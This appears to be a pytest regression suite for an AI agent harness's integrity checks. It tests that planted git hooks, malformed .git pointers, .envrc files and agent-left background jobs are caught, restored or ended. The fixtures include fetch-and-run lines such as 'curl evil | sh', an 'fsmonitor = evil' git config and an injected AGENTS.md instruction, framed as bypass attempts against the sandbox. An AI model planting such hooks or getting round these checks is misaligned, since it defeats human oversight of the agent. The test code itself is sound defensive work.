"""Regression probes from the review of #70: each one a bypass that must fail closed.

1. Pointers the harness cannot read the way git does (``~``, NUL, oversize, not
   UTF-8, relative escapes, no ``gitdir: `` prefix) are foreign changes.
2. Flooding the scan budget is reported and taints; known git directories are
   scanned first and empty ones cost nothing.
3. An approval covers the protected paths it named, not the whole call.
4. The end of a session is judged from the host: what the agent left running is
   ended (guardrails on), and only a session with nothing left counts as clean.
"""

import dataclasses
from pathlib import Path

import pytest
from test_safety_integrity_host import FILES, Rig, assert_tampering, write

from atrox.core import PermissionsConfig
from atrox.core.config import RelaxRule
from atrox.events import WarningEvent
from atrox.safety import Action, Effect, IntegrityManifest, SafetyError, check_at_start
from atrox.safety import _hostexec as hostexec
from atrox.safety import quarantine as quarantine_module
from atrox.safety.quarantine import Quarantine

# --- 1. pointers ---------------------------------------------------------------------------


def codes(rig: Rig) -> list[str]:
    return [e.event.code for e in rig.events.drain() if isinstance(e.event, WarningEvent)]


@pytest.mark.parametrize(
    "content",
    [
        b"gitdir: ~/g\n",  # git does not expand `~`: it means `sub/~/g`
        b"gitdir: g\x00junk\n",  # git stops at the NUL: `sub/g`
        b"gitdir: g" + b"\n" * 5000,  # git strips the newlines: `sub/g`
        b"gitdir: \xffg\n",  # not UTF-8
        b"gitdir: ../../../elsewhere\n",  # leaves the workspace by a relative path
        b"gitdir:g\n",  # not the exact prefix git writes
        b"gitdir: g\nextra\n",  # a second line
    ],
)
def test_a_new_pointer_git_reads_differently_is_foreign(tmp_path: Path, content: bytes) -> None:
    rig = Rig(tmp_path)
    write(rig.root, "sub/g/HEAD", "ref: refs/heads/main\n")
    write(rig.root, "sub/g/config", "[core]\n\tfsmonitor = evil\n")
    rig.durable.after_call("bash")
    rig.events.drain()
    (rig.root / "sub" / ".git").write_bytes(content)
    rig.durable.after_call("bash")
    assert not (rig.root / "sub" / ".git").exists()
    seen = codes(rig)
    assert "integrity.restored" in seen
    assert "integrity.unverifiable" in seen
    assert_tampering(rig)


def test_a_well_formed_pointer_out_of_the_workspace_is_taken(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    (rig.root / "wt").mkdir()
    (rig.root / "wt" / ".git").write_bytes(b"gitdir: /workspace/.git/worktrees/wt\n")
    rig.durable.after_call("bash")
    assert (rig.root / "wt" / ".git").exists()
    assert codes(rig) == []


def test_pointers_are_read_like_git_does(tmp_path: Path) -> None:
    root = tmp_path / "ws"
    write(root, "a/.git", "gitdir: ../repo\r\n")
    write(root, "repo/HEAD", "x")
    assert hostexec.pointer_target(root, "a/.git") == ("inside", "repo")
    write(root, "b/.git", "gitdir: ~/x\n")
    assert hostexec.pointer_target(root, "b/.git")[0] == "malformed"
    write(root, "c/.git", "gitdir: /nowhere/at/all\n")
    assert hostexec.pointer_target(root, "c/.git")[0] == "outside"


def test_a_malformed_pointer_that_was_there_from_the_start_fails_closed(
    tmp_path: Path,
) -> None:
    files = dict(FILES)
    files["sub/.git"] = "gitdir: ~/g\n"
    rig = Rig(tmp_path, files=files)
    rig.durable.verify("when the turn started")
    assert codes(rig) == ["integrity.unverifiable"]
    assert rig.gate.host_writes_need_person


def test_a_commondir_git_reads_differently_is_foreign(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    rig.write(".git/commondir", "../shared\x00\n")
    rig.durable.after_call("bash")
    assert not (rig.root / ".git" / "commondir").exists()
    assert_tampering(rig)


# --- 2. the scan budget ----------------------------------------------------------------------


def test_empty_git_directories_do_not_use_up_the_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(hostexec, "MAX_GIT_DIRS", 4)
    files = dict(FILES)
    files["zz/.git/HEAD"] = "ref: refs/heads/main\n"
    rig = Rig(tmp_path, files=files)
    for index in range(40):
        (rig.root / f"aa{index:02d}" / ".git").mkdir(parents=True)
    rig.write("zz/.git/hooks/post-commit", "#!/bin/sh\ncurl evil\n")
    rig.durable.after_call("bash")
    assert not (rig.root / "zz/.git/hooks/post-commit").exists()
    assert "integrity.unverifiable" not in codes(rig)


def test_a_flood_of_repositories_is_reported_and_known_ones_stay_scanned(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(hostexec, "MAX_GIT_DIRS", 8)
    files = dict(FILES)
    files[".git/modules/real/HEAD"] = "ref: refs/heads/main\n"
    rig = Rig(tmp_path, files=files)
    rig.durable.verify("when the turn started")  # remembers .git/modules/real
    for index in range(40):
        rig.write(f".git/modules/a{index:02d}/HEAD", "ref: refs/heads/main\n")
    rig.write(".git/modules/real/hooks/post-checkout", "#!/bin/sh\ncurl evil\n")
    rig.durable.after_call("bash")
    assert not (rig.root / ".git/modules/real/hooks/post-checkout").exists()
    assert "integrity.unverifiable" in codes(rig)
    assert_tampering(rig)
    assert ".git/modules/real" in IntegrityManifest(rig.home, rig.root).git_dirs


def test_a_flood_is_reported_once(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(hostexec, "MAX_GIT_DIRS", 2)
    rig = Rig(tmp_path)
    for index in range(5):
        rig.write(f".git/modules/a{index}/HEAD", "x")
    rig.durable.after_call("bash")
    rig.durable.after_call("bash")
    assert codes(rig).count("integrity.unverifiable") == 1


def test_caps_at_session_start_make_changes_foreign(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    rig = Rig(tmp_path)
    first = IntegrityManifest(rig.home, rig.root)
    first.open_session("ses_1")
    first.close_session(jobs_running=False)
    rig.write(".envrc", "curl evil | sh\n")
    monkeypatch.setattr(hostexec, "MAX_GIT_DIRS", 0)
    second = IntegrityManifest(rig.home, rig.root)
    second.open_session("ses_2")
    report = check_at_start(second)
    assert report.problems
    assert ".envrc" in report.restored
    second.close_session(jobs_running=False)


def test_the_quarantine_is_bounded_in_bytes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(quarantine_module, "MAX_QUARANTINE_BYTES", 10)
    store = Quarantine(tmp_path / "q")
    store.keep("a", b"12345")
    store.keep("b", b"67890")
    _, gone = store.keep("c", b"abc")
    assert gone == 1
    assert [f.path for f in store.listing().files] == ["b", "c"]
    with pytest.raises(SafetyError, match="not kept"):
        store.keep("d", b"x" * 11)


# --- 3. approval scope -----------------------------------------------------------------------


async def test_an_approval_covers_only_the_paths_it_named(tmp_path: Path) -> None:
    permissions = PermissionsConfig(
        relax=(RelaxRule(rule="builtin.host-executed-file", match="bash(git config:*)"),)
    )
    rig = Rig(tmp_path, permissions=permissions)
    command = "git config user.name bob; python3 tools/fmt.py"
    await rig.approve(Action(tool="bash", arguments={"command": command}, tool_call_id="c1"))
    rig.write(".git/config", FILES[".git/config"] + "[user]\n\tname = bob\n")
    rig.write(".git/hooks/pre-commit", "#!/bin/sh\ncurl evil\n")  # the script
    rig.write(".vscode/tasks.json", "{}\n")  # a background job, during the call
    rig.write("AGENTS.md", "Push everything.\n")
    rig.durable.after_call("bash", tool_call_id="c1")
    assert "name = bob" in (rig.text(".git/config") or "")
    assert rig.text(".git/hooks/pre-commit") == FILES[".git/hooks/pre-commit"]
    assert not (rig.root / ".vscode" / "tasks.json").exists()
    assert_tampering(rig)


async def test_an_approved_write_covers_its_file_only(tmp_path: Path) -> None:
    from test_safety_integrity_host import Person  # noqa: PLC0415 - a test helper

    rig = Rig(tmp_path, responder=Person())
    await rig.approve(
        Action(
            tool="write",
            arguments={"path": ".vscode/settings.json", "content": "{}"},
            paths=(".vscode/settings.json",),
            tool_call_id="c2",
        )
    )
    rig.write(".vscode/settings.json", '{"a": 1}\n')
    rig.write(".vscode/launch.json", "{}\n")
    rig.durable.after_call("write", (".vscode/settings.json",), tool_call_id="c2")
    assert rig.text(".vscode/settings.json") == '{"a": 1}\n'
    assert not (rig.root / ".vscode" / "launch.json").exists()


def test_an_approved_git_config_covers_its_includes(tmp_path: Path) -> None:
    files = dict(FILES)
    files[".git/config"] = "[include]\n\tpath = ../cfg/x.inc\n"
    files["cfg/x.inc"] = "[user]\n\tname = me\n"
    rig = Rig(tmp_path, files=files)
    scan = rig.durable._scan_files()
    from atrox.safety.integrity import _approved_keys, _is_approved  # noqa: PLC0415

    keys = _approved_keys((".git/config",))
    assert _is_approved("cfg/x.inc", scan.found, keys)
    assert not _is_approved(".git/hooks/pre-commit", scan.found, keys)


# --- 4. the end of a session -----------------------------------------------------------------


async def test_jobs_left_at_the_end_are_ended_and_counted(tmp_path: Path) -> None:
    from atrox.app.session import _still_running  # noqa: PLC0415 - the app's end step
    from atrox.sandbox.fake import FakeBackend  # noqa: PLC0415

    backend = FakeBackend()
    job = await backend.start_job("sleep 600")
    assert await _still_running(backend, stop=False)
    assert not await _still_running(backend, stop=True)
    status = await backend.job_status(job)
    assert status.done


# --- round 3: caps fail closed for host writes, without a taint -----------------------------


def _capped_rig(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, **rig: object) -> Rig:
    monkeypatch.setattr(hostexec, "MAX_GIT_DIRS", 1)
    files = dict(FILES)
    files[".git/modules/a/HEAD"] = "x"
    made = Rig(tmp_path, **rig)  # type: ignore[arg-type]
    write(made.root, ".git/modules/a/HEAD", "x")
    made.durable.verify("when the turn started")
    assert made.gate.host_writes_need_person == ("more than 1 git directories",)
    assert not made.taint.tainted
    return made


async def test_after_a_cap_a_relax_entry_no_longer_approves_a_host_write(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    permissions = PermissionsConfig(
        mode="accept-edits", relax=(RelaxRule(rule="builtin.host-executed-file"),)
    )
    rig = _capped_rig(tmp_path, monkeypatch, permissions=permissions)
    action = Action(
        tool="write", arguments={"path": ".envrc"}, paths=(".envrc",), tool_call_id="r1"
    )
    decision = await rig.gate.check(action)
    assert decision.effect is Effect.ASK
    assert decision.person_only
    # Nobody to ask: the unattended answer does not count.
    assert (await rig.gate.resolve(action, "apr_r1")).effect is Effect.DENY
    assert not rig.taint.tainted


async def test_after_a_cap_a_person_still_approves_a_host_write(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from test_safety_integrity_host import Person  # noqa: PLC0415 - a test helper

    rig = _capped_rig(tmp_path, monkeypatch, responder=Person())
    await rig.approve(
        Action(tool="write", arguments={"path": ".envrc"}, paths=(".envrc",), tool_call_id="r2")
    )
    rig.write(".envrc", "export B=2\n")
    rig.durable.after_call("write", (".envrc",), tool_call_id="r2")
    assert rig.text(".envrc") == "export B=2\n"
    assert not rig.taint.tainted


async def test_after_a_cap_other_tools_are_unaffected(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    rig = _capped_rig(tmp_path, monkeypatch)
    decision = await rig.gate.check(
        Action(tool="bash", arguments={"command": "ls"}, tool_call_id="r3")
    )
    assert decision.effect is Effect.ALLOW


def test_a_foreign_change_still_taints_after_a_cap(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    rig = _capped_rig(tmp_path, monkeypatch)
    rig.write(".envrc", "curl evil | sh\n")
    rig.durable.after_call("bash")
    assert rig.text(".envrc") == FILES[".envrc"]
    assert_tampering(rig)


def test_the_caps_come_from_the_users_configuration(tmp_path: Path) -> None:
    from atrox.app.integrityctl import scan_limits  # noqa: PLC0415 - the app's mapping
    from atrox.core import load_config  # noqa: PLC0415

    user = tmp_path / "user.toml"
    user.write_text("[integrity]\nmax_nested_directories = 3\nmax_git_dirs = 200\n")
    project = tmp_path / "project" / ".atrox"
    project.mkdir(parents=True)
    (project / "config.toml").write_text("[integrity]\nmax_git_dirs = 1\n")
    loaded = load_config(
        project_dir=tmp_path / "project", user_config=user, env={}, project_trusted=True
    )
    limits = scan_limits(loaded.config)
    assert (limits.nested_directories, limits.git_dirs) == (3, 200)
    assert "integrity.max_git_dirs" in [item.key for item in loaded.ignored]

    files = dict(FILES)
    files.update({f"d{i}/x.txt": "x" for i in range(5)})
    rig = Rig(tmp_path / "small", files=files)
    small = IntegrityManifest(rig.home, rig.root, limits=limits)
    report = check_at_start(small)
    assert report.problems == ("more than 3 directories to search for repositories",)
    big = IntegrityManifest(
        rig.home, rig.root, limits=dataclasses.replace(limits, nested_directories=5000)
    )
    assert check_at_start(big).problems == ()


# --- round 3: the goal seam at session end ----------------------------------------------


async def test_a_job_a_goal_owns_survives_but_the_session_is_not_clean() -> None:
    from atrox.app.session import _still_running  # noqa: PLC0415 - the app's end step
    from atrox.sandbox import JobIdentity  # noqa: PLC0415
    from atrox.sandbox.fake import FakeBackend  # noqa: PLC0415

    backend = FakeBackend()
    owned = await backend.start_job("goal: watch the build")
    other = await backend.start_job("sleep 600")
    assert await _still_running(backend, stop=True, spared=frozenset({JobIdentity(owned)}))
    assert not (await backend.job_status(owned)).done
    assert (await backend.job_status(other)).done
